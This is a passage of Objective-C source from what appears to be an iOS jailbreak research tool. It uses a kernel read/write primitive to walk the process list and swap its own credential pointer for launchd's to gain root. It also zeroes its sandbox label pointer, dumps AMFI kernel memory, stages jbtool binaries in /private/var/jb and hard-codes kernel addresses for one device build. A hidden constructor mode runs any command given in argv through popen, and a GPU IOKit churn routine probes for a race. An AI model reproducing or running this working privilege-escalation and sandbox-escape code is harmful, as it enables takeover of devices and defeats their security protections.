        uint64_t head = 0;
        KReadPtr(gExecLayout.allproc + info.kernelSlide, &head);
        uint64_t selfProc = 0, launchdProc = 0, proc = head;
        for (unsigned i = 0; proc && i < 4096; ++i) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == 1) launchdProc = proc;
            if (pid == getpid()) selfProc = proc;
            if (selfProc && launchdProc) break;
            proc = next;
        }
        if (!selfProc || !launchdProc) {
            PLog(@"proc lookup failed self=%#llx launchd=%#llx", selfProc,
                 launchdProc);
            if (session) krw_kread_bulk_session_end();
            krw_deinit();
            return;
        }
        uint64_t selfRO = 0, launchdRO = 0, selfCred = 0, launchdCred = 0;
        KReadPtr(selfProc + gExecLayout.procROOffset, &selfRO);
        KReadPtr(launchdProc + gExecLayout.procROOffset, &launchdRO);
        KReadPtr(selfRO + gExecLayout.procROCredOffset, &selfCred);
        KReadPtr(launchdRO + gExecLayout.procROCredOffset, &launchdCred);
        int32_t selfUid = -1, launchdUid = -1;
        KRead(selfCred + 0x18, &selfUid, 4);
        KRead(launchdCred + 0x18, &launchdUid, 4);
        PLog(@"selfProc=%#llx selfRO=%#llx selfCred=%#llx uid=%d", selfProc,
             selfRO, selfCred, selfUid);
        PLog(@"launchdProc=%#llx launchdRO=%#llx launchdCred=%#llx uid=%d",
             launchdProc, launchdRO, launchdCred, launchdUid);

        PLog(@"writing selfRO+%#x (p_ucred) = launchdCred %#llx",
             gExecLayout.procROCredOffset, launchdCred);
        int rc = krw_kwrite64_exact(selfRO + gExecLayout.procROCredOffset,
                                    launchdCred);
        PLog(@"write rc=%d now uid=%d euid=%d gid=%d", rc, getuid(),
             geteuid(), getgid());
        if (rc == 0 && getuid() == 0) {
            PLog(@"ROOT! testing sandbox and fs");
            PLog(@"Library entries=%d / entries=%d",
                 CountDirectory(@"/private/var/mobile/Library"),
                 CountDirectory(@"/"));
            int mk = mkdir("/private/var/jb", 0755);
            PLog(@"mkdir /private/var/jb -> %d errno=%d (%s)", mk, errno,
                 strerror(errno));
            int fd = open("/private/var/jb/.credswap", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            PLog(@"write /private/var/jb/.credswap -> fd=%d errno=%d", fd, errno);
            if (fd >= 0) { write(fd, "ok\n", 3); close(fd); }
            NSString *hi = NSBundle.mainBundle.bundlePath;
            TrySpawn(@"/bin/ps");
            TrySpawn(@"/usr/bin/meminfo");
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
        }
        // Restore our original credential pointer.
        int rrc = krw_kwrite64_exact(selfRO + gExecLayout.procROCredOffset,
                                     selfCred);
        PLog(@"restore rc=%d uid=%d euid=%d", rrc, getuid(), geteuid());

        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(rc == 0 ? @"DONE credswap" : @"FAIL credswap write");
    }
}


static uint64_t ReadU64At(uint64_t address, BOOL *ok)
{
    uint64_t raw = 0;
    BOOL read = KRead(address, &raw, sizeof raw);
    if (ok) *ok = read;
    return read ? raw : 0;
}

// Read-only by default; with `apply` it clears this process's own sandbox
// per-policy pointer (cred -> cr_label -> l_perpolicy[1]) and re-tests what
// the process is allowed to do (file reads and posix_spawn).
static void RunLabelProbe(BOOL apply)
{
    @autoreleasepool {
        PLog(@"== JB LABEL PROBE START pid=%d uid=%d apply=%d", getpid(),
             getuid(), apply);
        PLog(@"baseline Library=%d /=%d",
             CountDirectory(@"/private/var/mobile/Library"),
             CountDirectory(@"/"));
        if (!EnsureKRW()) {
            SaveStatus(@"FAIL label krw");
            return;
        }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;
        PLog(@"bulk session=%d", session);

        uint64_t head = 0;
        if (!KReadPtr(gExecLayout.allproc + info.kernelSlide, &head) || !head) {
            PLog(@"allproc read failed");
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label allproc");
            return;
        }
        uint64_t selfProc = 0, proc = head;
        for (unsigned i = 0; proc && i < 4096; ++i) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == getpid()) {
                selfProc = proc;
                break;
            }
            proc = next;
        }
        if (!selfProc) {
            PLog(@"self proc not found");
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label self");
            return;
        }
        uint64_t selfRO = 0, selfCred = 0;
        KReadPtr(selfProc + gExecLayout.procROOffset, &selfRO);
        KReadPtr(selfRO + gExecLayout.procROCredOffset, &selfCred);
        BOOL ok = NO;
        uint64_t rawLabel = ReadU64At(selfCred + gExecLayout.credLabelOffset, &ok);
        uint64_t label = Strip(rawLabel);
        PLog(@"selfProc=%#llx selfRO=%#llx selfCred=%#llx rawLabel=%#llx "
             @"label=%#llx ok=%d", selfProc, selfRO, selfCred, rawLabel, label, ok);
        uint64_t rawSandbox = ReadU64At(label + gExecLayout.labelSandboxOffset, &ok);
        uint64_t sandbox = Strip(rawSandbox);
        PLog(@"rawSandbox=%#llx sandbox=%#llx ok=%d", rawSandbox, sandbox, ok);

        uint8_t buf[0x40] = {0};
        if (KRead(label, buf, sizeof buf)) HexDump(@"label", buf, sizeof buf);
        memset(buf, 0, sizeof buf);
        if (KRead(sandbox, buf, sizeof buf)) HexDump(@"sandbox", buf, sizeof buf);

        unsigned shared = 0, walked = 0;
        proc = head;
        while (proc && walked < 4096) {
            uint64_t next = 0, ro = 0, cred = 0;
            if (!KReadPtr(proc, &next)) break;
            KReadPtr(proc + gExecLayout.procROOffset, &ro);
            if (ro) KReadPtr(ro + gExecLayout.procROCredOffset, &cred);
            if (cred) {
                uint64_t lblRaw = ReadU64At(cred + gExecLayout.credLabelOffset,
                                            NULL);
                if (Strip(lblRaw) == label) ++shared;
            }
            ++walked;
            proc = next;
        }
        PLog(@"label shared by %u of %u procs", shared, walked);

        if (!apply) {
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"DONE label probe read-only");
            return;
        }
        if (shared > 1) {
            PLog(@"refusing to clear slot: label shared by %u procs", shared);
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label shared");
            return;
        }

        uint64_t slot = label + gExecLayout.labelSandboxOffset;
        PLog(@"zeroing sandbox pointer at %#llx", slot);
        int zrc = krw_kzero64(slot);
        uint64_t after = ReadU64At(slot, &ok);
        PLog(@"kzero64 rc=%d readback=%#llx ok=%d", zrc, after, ok);

        PLog(@"after zero: Library=%d /=%d",
             CountDirectory(@"/private/var/mobile/Library"),
             CountDirectory(@"/"));
        TrySpawn(@"/bin/ps");
        TrySpawn(@"/usr/bin/meminfo");
        NSString *hi = NSBundle.mainBundle.bundlePath;
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
        PLog(@"post-zero tests done uid=%d", getuid());

        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE label probe apply");
    }
}

// Pure read-only dump of AMFI's resolved __auth_got/__got and its __DATA globals.
// No RemoteCall, no writes — finishes in a couple seconds after EnsureKRW.
static void DumpAmfiGot(void)
{
    @autoreleasepool {
        PLog(@"== AMFI GOT DUMP START ==");
        if (!EnsureKRW()) { SaveStatus(@"FAIL amfigot krw"); return; }
        uint64_t slide = krw_info().kernelSlide;
        BOOL sess = (krw_kread_bulk_session_begin() == KRWStatusOK);
        struct { uint64_t va; size_t size; const char *tag; } ranges[] = {
            { UINT64_C(0xfffffe0008130000), 0x5000, "DC" },   // AMFI __DATA_CONST GOT/flags neighborhood
            { UINT64_C(0xfffffe000b95de80), 0x700,  "DATA" }, // AMFI __DATA globals
        };
        for (int r = 0; r < 2; ++r) {
            uint8_t *buf = calloc(1, ranges[r].size + 64);
            int st = krw_kreadbuf(ranges[r].va + slide, buf, ranges[r].size);
            PLog(@"%sREAD base=0x%llx size=%zx rc=%d sess=%d", ranges[r].tag,
                 ranges[r].va + slide, ranges[r].size, st, sess);
            if (st == KRWStatusOK) {
                // Emit 16 qwords (128 bytes) per line as hex tokens for easy offline parsing.
                for (size_t off = 0; off < ranges[r].size; off += 128) {
                    NSMutableString *hexs = [NSMutableString string];
                    for (size_t j = off; j < off + 128 && j < ranges[r].size; j += 8) {
                        uint64_t v = 0;
                        memcpy(&v, buf + j, 8);
                        [hexs appendFormat:@"%016llx ", (unsigned long long)v];
                    }
                    PLog(@"%s %zx %@", ranges[r].tag, off, hexs);
                }
                NSString *fn = [NSString stringWithFormat:@"amfi_%s.bin", ranges[r].tag];
                [[NSData dataWithBytes:buf length:ranges[r].size]
                    writeToFile:DocumentsPath(fn) atomically:YES];
            }
            free(buf);
        }
        if (sess) krw_kread_bulk_session_end();
        krw_deinit();
        PLog(@"== AMFI GOT DUMP DONE ==");
        SaveStatus(@"DONE amfigot");
    }
}

static void RunLocalSpawnProbe(void)
{
    @autoreleasepool {
        PLog(@"== LOCAL SPAWN PROBE START uid=%d ==", getuid());
        EnsureSandboxTokens();
        NSString *bundleBin = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"jbtool-dev"];
        chmod(bundleBin.fileSystemRepresentation, 0755);
        NSArray<NSString *> *paths = @[
            bundleBin,
            @"/private/var/jb/jbtool",
            @"/private/var/jb/jbtool-gta",
            @"/usr/sbin/netstat",
        ];
        for (NSString *p in paths) {
            struct stat st;
            int sr = stat(p.fileSystemRepresentation, &st);
            char *argv[] = { (char *)p.fileSystemRepresentation, (char *)"-test", NULL };
            pid_t pid = -1;
            posix_spawnattr_t attr;
            posix_spawnattr_init(&attr);
            int rc = posix_spawn(&pid, p.fileSystemRepresentation, NULL, &attr, argv, environ);
            posix_spawnattr_destroy(&attr);
            int wst = 0;
            if (rc == 0) {
                for (int k = 0; k < 40; ++k) {
                    pid_t w = waitpid(pid, &wst, WNOHANG);
                    if (w == pid) break;
                    usleep(50000);
                }
            }
            PLog(@"LSPAWN %@ stat=%d mode=%#o spawn_rc=%d errno=%d pid=%d wst=%#x sig=%d exited=%d exitcode=%d",
                 p, sr, sr==0 ? (st.st_mode & 07777) : 0, rc, rc, pid, wst,
                 WIFSIGNALED(wst) ? WTERMSIG(wst) : 0, WIFEXITED(wst), WIFEXITED(wst) ? WEXITSTATUS(wst) : -1);
        }
        PLog(@"== LOCAL SPAWN PROBE DONE ==");
        SaveStatus(@"DONE local spawn");
    }
}

static void RunSysPathsProbe(void)
{
    @autoreleasepool {
        EnsureSandboxTokens();
        NSArray *paths = @[@"/bin/sh", @"/bin/zsh", @"/bin/bash", @"/usr/bin/env", @"/usr/bin/python3", @"/usr/bin/curl", @"/usr/bin/sqlite3", @"/usr/libexec/plistutil", @"/bin/launchctl", @"/usr/sbin/syslogd", @"/usr/libexec/xpcproxy"];
        for (NSString *p in paths) {
            struct stat st;
            int r = stat(p.fileSystemRepresentation, &st);
            PLog(@"SYSPATH %@ r=%d mode=%#o size=%lld", p, r, r==0?st.st_mode&07777:0, r==0?(long long)st.st_size:0);
        }
        NSArray *dirs = @[@"/bin", @"/sbin", @"/usr/bin", @"/usr/sbin", @"/usr/libexec"];
        for (NSString *d in dirs) {
            NSArray *c = [NSFileManager.defaultManager contentsOfDirectoryAtPath:d error:nil];
            PLog(@"SYSDIR %@ count=%lu items=%@", d, (unsigned long)c.count, [c componentsJoinedByString:@","]);
        }
        int mcnt = getfsstat(NULL, 0, MNT_NOWAIT);
        if (mcnt > 0) {
            struct statfs *sfs = calloc((size_t)mcnt, sizeof(struct statfs));
            int n = getfsstat(sfs, (int)(mcnt * sizeof(struct statfs)), MNT_NOWAIT);
            for (int i = 0; i < n; ++i) {
                PLog(@"MOUNT %s on %s type=%s flags=0x%x (noexec=%d nosuid=%d ro=%d)",
                     sfs[i].f_mntfromname, sfs[i].f_mntonname, sfs[i].f_fstypename,
                     sfs[i].f_flags, !!(sfs[i].f_flags & MNT_NOEXEC),
                     !!(sfs[i].f_flags & MNT_NOSUID), !!(sfs[i].f_flags & MNT_RDONLY));
            }
            free(sfs);
        }
        PLog(@"== SYSPATH PROBE DONE ==");
        SaveStatus(@"DONE syspath");
    }
}

// Self-contained root + unsandboxed exec probe on THIS process.
// Uses ONLY krw_kwrite64_observed inside an open bulk session (no transient
// zero, no RemoteCall, no external daemon target). Restores state afterwards.
static void RunSelfRootExecProbe(void)
{
    @autoreleasepool {
        PLog(@"== SELF ROOT EXEC START pid=%d uid=%d euid=%d ==", getpid(), getuid(), geteuid());
        EnsureKernelcache();
        if (!EnsureKRW()) { SaveStatus(@"FAIL selfroot krw"); return; }
        KRWInfo info = krw_info();
        if (krw_kread_bulk_session_begin() != KRWStatusOK) {
            PLog(@"SELFROOT bulk session unavailable");
            krw_deinit();
            SaveStatus(@"FAIL selfroot bulk");
            return;
        }
        uint64_t head = 0;
        KReadPtr(gExecLayout.allproc + info.kernelSlide, &head);
        uint64_t selfProc = 0, ldProc = 0, p = head;
        for (int i = 0; p && i < 2048 && (!selfProc || !ldProc); ++i) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(p, &next) || !KRead(p + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == getpid()) selfProc = p;
            if (pid == 1) ldProc = p;
            p = next;
        }
        uint64_t selfRO = 0, selfCred = 0, ldRO = 0, ldUcred = 0;
        if (selfProc) {
            KReadPtr(selfProc + gExecLayout.procROOffset, &selfRO);
            if (selfRO) KReadPtr(selfRO + gExecLayout.procROCredOffset, &selfCred);
        }
        if (ldProc) {
            KReadPtr(ldProc + gExecLayout.procROOffset, &ldRO);
            if (ldRO) KReadPtr(ldRO + gExecLayout.procROCredOffset, &ldUcred);
        }
        uint64_t rawLbl = 0;
        if (selfCred) KReadPtr(selfCred + gExecLayout.credLabelOffset, &rawLbl);
        uint64_t lbl = Strip(rawLbl);
        uint64_t sbxSlot = lbl ? lbl + gExecLayout.labelSandboxOffset : 0;
        uint64_t sbxVal = 0;
        if (sbxSlot) KReadPtr(sbxSlot, &sbxVal);
        uint64_t credSlot = selfRO ? selfRO + gExecLayout.procROCredOffset : 0;
        PLog(@"SELFROOT ptrs selfProc=%#llx selfRO=%#llx selfCred=%#llx lbl=%#llx sbxSlot=%#llx sbxVal=%#llx ldUcred=%#llx",
             selfProc, selfRO, selfCred, lbl, sbxSlot, sbxVal, ldUcred);

        int wSbx = -1, wCred = -1;
        uint64_t rbSbx = 0xdead, rbCred = 0xdead;
        if (sbxSlot && sbxVal && ldUcred && credSlot) {
            wSbx = krw_kwrite64_observed(sbxSlot, 0);
            KReadPtr(sbxSlot, &rbSbx);
            PLog(@"SELFROOT clear self sbx rc=%d rb=%#llx", wSbx, rbSbx);
            wCred = krw_kwrite64_observed(credSlot, ldUcred);
            KReadPtr(credSlot, &rbCred);
            PLog(@"SELFROOT swap ucred rc=%d rb=%#llx uid now=%d euid=%d", wCred, rbCred, getuid(), geteuid());
        }
        krw_kread_bulk_session_end();

        if (wCred == 0 && getuid() == 0) {
            PLog(@"SELFROOT ROOT+UNSANDBOXED ACTIVE: uid=%d euid=%d gid=%d Library=%d /=%d rootDir=%d",
                 getuid(), geteuid(), getgid(),
                 CountDirectory(@"/private/var/mobile/Library"), CountDirectory(@"/"),
                 CountDirectory(@"/private/var/root"));
            DumpDirectory(@"/", 40);
            DumpDirectory(@"/private/var/root", 20);

            NSString *bp = NSBundle.mainBundle.bundlePath;
            // Re-write fresh inodes (unlink first) so vnode signature cache is fresh.
            NSString *jdst = @"/private/var/jb/jbtool";
            unlink(jdst.fileSystemRepresentation);
            NSData *jbin = [NSData dataWithContentsOfFile:[bp stringByAppendingPathComponent:@"jbtool-dev"]];
            BOOL jw = [jbin writeToFile:jdst atomically:NO];
            chmod(jdst.fileSystemRepresentation, 0755);
            NSString *pdst = @"/private/var/jb/embedded.mobileprovision";
            unlink(pdst.fileSystemRepresentation);
            NSData *pbin = [NSData dataWithContentsOfFile:[bp stringByAppendingPathComponent:@"dev-embedded.mobileprovision"]];
            BOOL pw = [pbin writeToFile:pdst atomically:NO];
            chmod(pdst.fileSystemRepresentation, 0644);
            struct stat stj = {0}, stp = {0};
            stat(jdst.fileSystemRepresentation, &stj);
            stat(pdst.fileSystemRepresentation, &stp);
            PLog(@"SELFROOT fresh stage jbtool w=%d size=%lld mode=%#o prof w=%d size=%lld",
                 jw, (long long)stj.st_size, stj.st_mode & 0777, pw, (long long)stp.st_size);

            unlink("/private/var/mobile/.jbtool_tool");
            TrySpawn(@"/sbin/mount");
            TrySpawn(jdst);
            NSString *out = [NSString stringWithContentsOfFile:@"/private/var/mobile/.jbtool_tool" encoding:NSUTF8StringEncoding error:nil];
            PLog(@"SELFROOT jbtool marker content: %@", out ?: @"(nil)");
            TrySpawn([bp stringByAppendingPathComponent:@"jbtool-dev"]);
            TrySpawn([bp stringByAppendingPathComponent:@"t_id"]);
            TrySpawn([bp stringByAppendingPathComponent:@"t_copy"]);
        } else {
            PLog(@"SELFROOT NOT ROOT after swap: uid=%d euid=%d", getuid(), geteuid());
        }

        // Restore original pointers cleanly.
        if (krw_kread_bulk_session_begin() == KRWStatusOK) {
            if (sbxSlot && sbxVal) krw_kwrite64_observed(sbxSlot, sbxVal);
            if (credSlot && selfCred) krw_kwrite64_observed(credSlot, selfCred);
            uint64_t rb1 = 0, rb2 = 0;
            if (credSlot) KReadPtr(credSlot, &rb1);
            if (sbxSlot) KReadPtr(sbxSlot, &rb2);
            krw_kread_bulk_session_end();
            PLog(@"SELFROOT restored cred=%#llx sbx=%#llx uid=%d", rb1, rb2, getuid());
        }
        PLog(@"SELFROOT krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE selfroot exec");
    }
}

void JBProbeRun(void)
{
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-self-root-exec"]) {
            RunSelfRootExecProbe();
            usleep(500*1000);
            exit(0);
        }
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-local-spawn"]) {
            RunLocalSpawnProbe();
            usleep(300*1000);
            exit(0);
        }
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-syspath"]) { RunSysPathsProbe(); usleep(200*1000); exit(0); }
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-amfi-got"]) {
            DumpAmfiGot();
            usleep(300 * 1000);
            exit(0);
        }
        EnsureKernelcache();
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-root-probe"]) {
            RunRootProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-exec-probe"]) {
            RunExecProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-ent-scan"]) {
            RunEntScan();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-census"]) {
            RunCensusProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-remote-probe"]) {
            RunRemoteProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-cred-swap"]) {
            RunCredSwapProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-label-probe"]) {
            RunLabelProbe(NO);
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-label-apply"]) {
            RunLabelProbe(YES);
        } else {
            RunProbe();
        }
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            exit(0);
        });
    });
}

// Root child-mode launcher: invoked when the already-trusted Demo main binary is
// spawned by a root daemon with `--jb-child ...` arguments. Runs before SwiftUI @main.
__attribute__((constructor(101)))
static void DemoJbChildEntry(void)
{
    int argc = *_NSGetArgc();
    char **argv = *_NSGetArgv();
    if (argc < 2 || strcmp(argv[1], "--jb-child") != 0) return;
    extern char **environ;
    unsetenv("DYLD_INSERT_LIBRARIES");
    NSString *mode = argc >= 3 ? [NSString stringWithUTF8String:argv[2]] : @"probe";
    NSString *out = [NSString stringWithFormat:
        @"uid=%d euid=%d gid=%d pid=%d ppid=%d mode=%s time=%f\n",
        getuid(), geteuid(), getgid(), getpid(), getppid(), mode.UTF8String ?: "?", NSDate.timeIntervalSinceReferenceDate];
    NSString *marker = @"/private/var/mobile/.jb_child_proof.txt";
    [out writeToFile:marker atomically:NO encoding:NSUTF8StringEncoding error:nil];
    // Also write into /private/var/jb to test write access there
    [[NSString stringWithFormat:@"jbok %s\n", mode.UTF8String] writeToFile:@"/private/var/jb/.child_jb_ok" atomically:NO encoding:NSUTF8StringEncoding error:nil];
    if ([mode isEqualToString:@"sh"] && argc >= 4) {
        const char *cmd = argv[3];
        FILE *fp = popen(cmd, "r");
        NSMutableString *buf = [NSMutableString string];
        if (fp) {
            char line[512];
            while (fgets(line, sizeof line, fp)) [buf appendString:[NSString stringWithUTF8String:line]];
            int st = pclose(fp);
            [buf appendFormat:@"\nexit=%d\n", st];
        } else {
            [buf appendFormat:@"popen failed errno=%d\n", errno];
        }
        [buf writeToFile:@"/private/var/mobile/.jb_child_sh.out" atomically:NO encoding:NSUTF8StringEncoding error:nil];
    }
    if ([mode isEqualToString:@"sh"] && argc >= 4) {
        NSString *shres = [NSString stringWithContentsOfFile:@"/private/var/mobile/.jb_child_sh.out" encoding:NSUTF8StringEncoding error:nil];
        NSLog(@"[JBCHILD] SH RESULT:\n%@", shres);
    }
    NSLog(@"[JBCHILD] ALIVE marker=%@ jbWriteExists=%d", out, [[NSFileManager defaultManager] fileExistsAtPath:@"/private/var/jb/.from_root_child"]);
    fflush(NULL);
    sleep(2);
    _exit(0);
}

// ============================================================================
// UAT T8150 (iPhone18,4 / 24A437) baseline probe: H-page microsecond observation
// and exact-ABI IOKit queue churn. Launch with --uat-base.
// Static addresses re-derived from kernelcache.iphone18,4-24A437.macho.
// ============================================================================
static uint64_t kUAT_HGlobStatic   = 0xfffffe000b80ec50ULL; // gfx-handoff-base (GPU handoff region, DT)
static uint64_t kUAT_ModeStatic   = 0xfffffe000b8b2a80ULL; // IOUAT Mode u64
static uint64_t kUAT_DbgMaskStatic= 0xfffffe000b8b2a88ULL; // IOUAT debug mask byte

static void UATWriteReport(NSString *name)
{
    NSString *p = DocumentsPath(name);
    NSData *d = [gLog dataUsingEncoding:NSUTF8StringEncoding];
    [d writeToFile:p atomically:YES];
    // also mirror to a fixed mobile-visible path for convenience if writable
    [d writeToFile:@"/tmp/uat_base.log" atomically:YES];
}


static volatile int gUATStop=0;
static volatile uint64_t gUATQOk=0, gUATQDelOk=0;
static void* UATChurnThread(void* arg){
    io_connect_t conn=(io_connect_t)(uintptr_t)arg;
    uint8_t qIn[0x410]; uint8_t qOut[16];
    while(!__atomic_load_n(&gUATStop,__ATOMIC_RELAXED)){
        memset(qIn,0,sizeof qIn); memset(qOut,0,sizeof qOut);
        size_t outSz=16;
        kern_return_t kr=IOConnectCallMethod(conn,6,NULL,0,qIn,0x410,NULL,NULL,qOut,&outSz);
        if(kr==KERN_SUCCESS){
            uint64_t qid=*(uint64_t*)qOut;
            uint64_t inId[1]={qid};
            kern_return_t kd=IOConnectCallMethod(conn,7,inId,1,NULL,0,NULL,NULL,NULL,NULL);
            __atomic_add_fetch(&gUATQOk,1,__ATOMIC_RELAXED);
            if(kd==KERN_SUCCESS) __atomic_add_fetch(&gUATQDelOk,1,__ATOMIC_RELAXED);
        }
    }
    return NULL;
}

__attribute__((constructor(102)))
static void UATBaseEntry(void)
{
    int argc = *_NSGetArgc();
    char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--uat-base") == 0) hit = YES;
    // devicectl positional args may not reach the app; also accept env trigger
    if (!hit && getenv("UAT_BASE") != NULL) hit = YES;
    if (!hit) return;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"UAT_BASE begin pid=%d", getpid());
            UATWriteReport(@"uat_base.log");
            EnsureKernelcache();
            int st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st == KRWStatusSlideStaged)
                st = krw_init(^(NSString *line) { PLog(@"krw: %@", line); });
            if (st != KRWStatusOK) {
                PLog(@"krw_init FAIL (%d): %@", st, krw_last_error());
                UATWriteReport(@"uat_base.log");
                exit(1);
            }
            KRWInfo info = krw_info();
            uint64_t slide = info.kernelSlide;
            PLog(@"KRW ready slide=0x%llx caps=0x%llx", slide, info.capabilities);

            BOOL bulk = (krw_kread_bulk_session_begin() == 0);
            PLog(@"bulk session begin=%d", bulk);

            uint64_t modeVal = 0, H = 0, dbgVal = 0;
            BOOL r1 = (krw_kreadbuf(kUAT_ModeStatic + slide, &modeVal, 8) == 0);
            BOOL r2 = (krw_kreadbuf(kUAT_HGlobStatic + slide, &H, 8) == 0);
            uint8_t dbgB = 0;
            BOOL r3 = (krw_kreadbuf(kUAT_DbgMaskStatic + slide, &dbgB, 1) == 0);
            dbgVal = dbgB;
            PLog(@"MODE[%#llx] readOk=%d val=%llu | HGLOB[%#llx] readOk=%d H=%#llx | DBG[%#llx] readOk=%d val=%u",
                 kUAT_ModeStatic + slide, r1, modeVal,
                 kUAT_HGlobStatic + slide, r2, H,
                 kUAT_DbgMaskStatic + slide, r3, (unsigned)dbgVal);
            UATWriteReport(@"uat_base.log");

            if (r2 && H != 0) {
                uint8_t head[32] = {0};
                if (krw_kreadbuf(H, head, 32) == 0) {
                    uint64_t m0 = *(uint64_t *)head;
                    uint64_t m1 = *(uint64_t *)(head + 8);
                    PLog(@"H head magic0=0x%llx magic1=0x%llx (expect 0x4b1d000000000002)", m0, m1);
                    // read 16B at H+0x10 (flag0/flag1/turn/active_ctx) and 40B at H+0x620
                    uint64_t hdr[2] = {0,0};
                    uint8_t tail[40] = {0};
                    krw_kreadbuf(H + 0x10, hdr, 16);
                    krw_kreadbuf(H + 0x620, tail, 40);
                    uint8_t pwOff = tail[0x638 - 0x620];
                    PLog(@"initial H+10: flag0=%u flag1=%u turn=%u activeCtx=%u | flush64_state=%u powered_off=%u",
                         ((uint8_t*)hdr)[0], ((uint8_t*)hdr)[1],
                         *(uint32_t*)((uint8_t*)hdr + 4), *(uint32_t*)((uint8_t*)hdr + 8),
                         *(uint32_t*)tail, pwOff);

                    // IOServiceOpen AGX clientType=1, queue churn via exact ABI sel6/sel7
                    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAccelerator"));
                    io_connect_t conn = 0;
                    kern_return_t krOpen = (svc) ? IOServiceOpen(svc, mach_task_self(), 1, &conn) : -1;
                    if (svc) IOObjectRelease(svc);
                    PLog(@"AGX IOServiceOpen ct=1 kr=0x%x conn=%u", krOpen, conn);

                    if (krOpen == KERN_SUCCESS) {
                        // 4 worker threads doing sel 6 / sel 7 queue create-delete churn for 5s
                        gUATStop=0; gUATQOk=0; gUATQDelOk=0;
                        pthread_t ths[4];
                        for (int w = 0; w < 4; ++w) pthread_create(&ths[w], NULL, UATChurnThread, (void*)(uintptr_t)conn);
                        uint64_t t0 = mach_absolute_time();
                        
                        // main sampler: pure C loop reading H+0x10 (8B) + H+0x620 (40B) via bulk session
                        uint64_t samples = 0, fwHi = 0, fwEdges = 0, apHi = 0, st64nz = 0, overlap = 0;
                        uint32_t lastFw = 0;
                        uint64_t minH = 0xffffffffULL, maxH = 0;
                        while (mach_absolute_time() - t0 < 5ULL * 1000000000ULL) {
                            uint8_t b10[16], b620[40];
                            if (krw_kreadbuf(H + 0x10, b10, 16) != 0) continue;
                            uint32_t f10 = *(uint32_t *)(b10 + 0); // flag0/flag1 packed
                            uint32_t fw = b10[1];
                            uint32_t ap = b10[0];
                            uint32_t active = *(uint32_t *)(b10 + 8);
                            if (krw_kreadbuf(H + 0x620, b620, 40) != 0) continue;
                            uint32_t st64 = *(uint32_t *)b620;
                            samples++;
                            if (fw) fwHi++;
                            if (fw && !lastFw) fwEdges++;
                            lastFw = fw;
                            if (ap) apHi++;
                            if (st64) st64nz++;
                            if (fw && st64) overlap++;
                            if (active < minH) minH = active;
                            if (active > maxH) maxH = active;
                            (void)f10;
                        }
                        __atomic_store_n(&gUATStop, 1, __ATOMIC_RELAXED);
                        usleep(300000);
                        double sec = (double)(mach_absolute_time() - t0) / 1e9;
                        PLog(@"Q_CHURN 5s result: samples=%llu rate=%.0f/s qOk~=%llu qDelOk~=%llu", samples, samples/sec, gUATQOk, gUATQDelOk);
                        PLog(@"H stats: fwHi=%llu fwEdges=%llu apHi(SPTM flag H+0x10)=%llu st64nz=%llu overlap=%llu active_ctx min=%#x max=%#x",
                             fwHi, fwEdges, apHi, st64nz, overlap, minH, maxH);
                        IOServiceClose(conn);
                    }
                }
            }

            if (bulk) krw_kread_bulk_session_end();
            PLog(@"UAT_BASE done (KRW left active; debug mask untouched=%u)", (unsigned)dbgVal);
            UATWriteReport(@"uat_base.log");
            exit(0);
        }
    });
}

// ============================================================================
// CTX-RACE v1 (2026-12-30): the decisive experiment from slop27's master doc
// (§8 item 1), translated to our native toolchain — NOT a port.
